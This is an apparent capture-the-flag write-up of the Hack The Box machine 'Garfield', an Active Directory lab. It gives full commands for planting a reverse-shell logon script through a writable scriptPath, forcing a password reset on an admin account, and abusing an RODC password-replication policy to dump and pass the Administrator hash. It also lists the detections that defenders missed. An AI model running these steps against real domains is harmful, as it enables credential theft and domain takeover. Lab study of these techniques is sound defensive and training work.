---
aliases: ["/writeups/htb-garfield/"]
title: "HTB — Garfield"
date: 2026-11-24
side: "red"
summary: "Write access to a logon-script attribute plants a payload that runs as a target user, ForceChangePassword reaches an admin account, and an RODC credential-replication-policy abuse caches and dumps the Administrator hash for a pass-the-hash to the real DC."
tags: ["htb-machine", "active-directory", "bloodyad", "logon-script", "rodc", "pass-the-hash"]
---
**Box:** Garfield &nbsp;·&nbsp; **OS:** Windows (AD / `garfield.htb`) &nbsp;·&nbsp; **Difficulty:** Medium &nbsp;·&nbsp; **IP:** 10.129.209.45

{{< figure src="solved.png" alt="HTB solved badge for Garfield" class="solved-badge" >}}

Garfield is a hands-on tour of Active Directory ACL abuse: a user whose write permissions let you hijack another user's **logon script**, a **ForceChangePassword** edge to an admin account, and a root finish that abuses a **Read-Only Domain Controller's** password-replication policy to cache and extract the Administrator hash.

## Enumeration

Starting creds are `j.arbuckle : Th1sD4mnC4t!@1978`. BloodHound and shares look empty at first (an MTU quirk on the VPN — `sudo ifconfig tun0 mtu 1200` fixes it), so enumerate ACLs directly with bloodyAD:

```bash
bloodyAD --host DC01.garfield.htb -u j.arbuckle -p 'Th1sD4mnC4t!@1978' get writable --detail
```

Among the writable attributes: `scriptPath` (**WRITE**) on `Guest`, `Liz Wilson`, and `Liz Wilson ADM`, plus `msDS-AllowedToActOnBehalfOfOtherIdentity` on `Jon Arbuckle`. The `scriptPath` write is the cleanest path — it controls a user's **logon script**.

## Foothold — logon-script hijack → l.wilson

The `SYSVOL` share's `scripts` directory turns out to be writable despite showing READ. Drop a reverse-shell batch file there, then point `Liz Wilson`'s `scriptPath` at it so it runs when she logs on:

```bash
smbclient //DC01.garfield.htb/SYSVOL -U 'j.arbuckle%...' -c 'cd garfield.htb\scripts\; put rev.bat'
bloodyAD -u j.arbuckle -p '...' -d garfield.htb --host 10.129.209.45 \
  set object "CN=Liz Wilson,CN=Users,DC=garfield,DC=htb" scriptPath -v rev.bat
```

{{< figure src="01-logon-script.png" alt="Writing a logon script to SYSVOL and setting the scriptPath attribute" caption="Planting rev.bat in SYSVOL and pointing Liz Wilson's scriptPath at it." >}}

A shell returns as **l.wilson**, who has `ForceChangePassword` over `l.wilson_adm`:

```powershell
$pass = ConvertTo-SecureString 'bambo@123' -AsPlainText -Force
Set-ADAccountPassword -Identity l.wilson_adm -NewPassword $pass -Reset
```

`l.wilson_adm` has WinRM — that's the user flag:

```bash
evil-winrm -i 10.129.209.45 -u l.wilson_adm -p 'bambo@123'   # user.txt
```

## Privilege escalation — RODC password-replication abuse

{{< figure src="02-rodc.png" alt="The RODC pivot and password replication policy" caption="Pivoting to the RODC to abuse its password-replication policy." >}}

The environment has a **Read-Only Domain Controller** (RODC01, on an internal `192.168.100.0/24`). An RODC only caches credentials for accounts its **password-replication policy** allows — by default Administrator is *denied*. But `l.wilson_adm` can be made an RODC admin and can rewrite that policy. The chain:

1. **Pivot in** — chisel reverse SOCKS from DC01 so proxychains can reach RODC01.
2. **Rewrite the policy** — add `l.wilson_adm` to `RODC Administrators`, set `managedBy` on the RODC computer object, and add `Domain Admins` to `msDS-RevealOnDemandGroup` (the allow list) while clearing the deny list.
3. **Force replication** — tell the RODC to cache Administrator's password now:

```bash
repadmin /rodcpwdrepl RODC01 DC01.garfield.htb "CN=Administrator,CN=Users,DC=garfield,DC=htb"
```

4. **Extract the cached hash** from the RODC's LSA (Defender isn't running there), then **pass-the-hash** to the real DC:

```bash
# on RODC01, via the SOCKS pivot — lsadump the cached Administrator secret
# then:
impacket-wmiexec garfield.htb/Administrator@10.129.212.206 \
  -hashes aad3b435b51404eeaad3b435b51404ee:ee238f6debc752010428f20875b092d5
# type C:\Users\Administrator\Desktop\root.txt
```

## What a defender should have caught

- **Write access to `scriptPath`/SYSVOL scripts.** Controlling a user's logon script is code execution as that user. No low-privilege account should be able to write another user's `scriptPath` or the SYSVOL scripts directory — audit these ACLs and alert on `scriptPath` changes.
- **A `ForceChangePassword` edge to an admin.** That single ACL turns `l.wilson` into `l.wilson_adm`. BloodHound run defensively surfaces these edges; privileged accounts shouldn't be resettable by ordinary users.
- **A writable RODC password-replication policy.** Letting a non-DA rewrite `msDS-RevealOnDemandGroup` and manage the RODC object defeats the entire point of a read-only DC. Lock down the RODC computer object's ACL and the `RODC Administrators` membership, and monitor changes to the replication policy.
- **No alerting on on-demand replication of a DA password.** `repadmin /rodcpwdrepl` for the Administrator account is a loud, high-signal event — directory-service auditing should flag it.
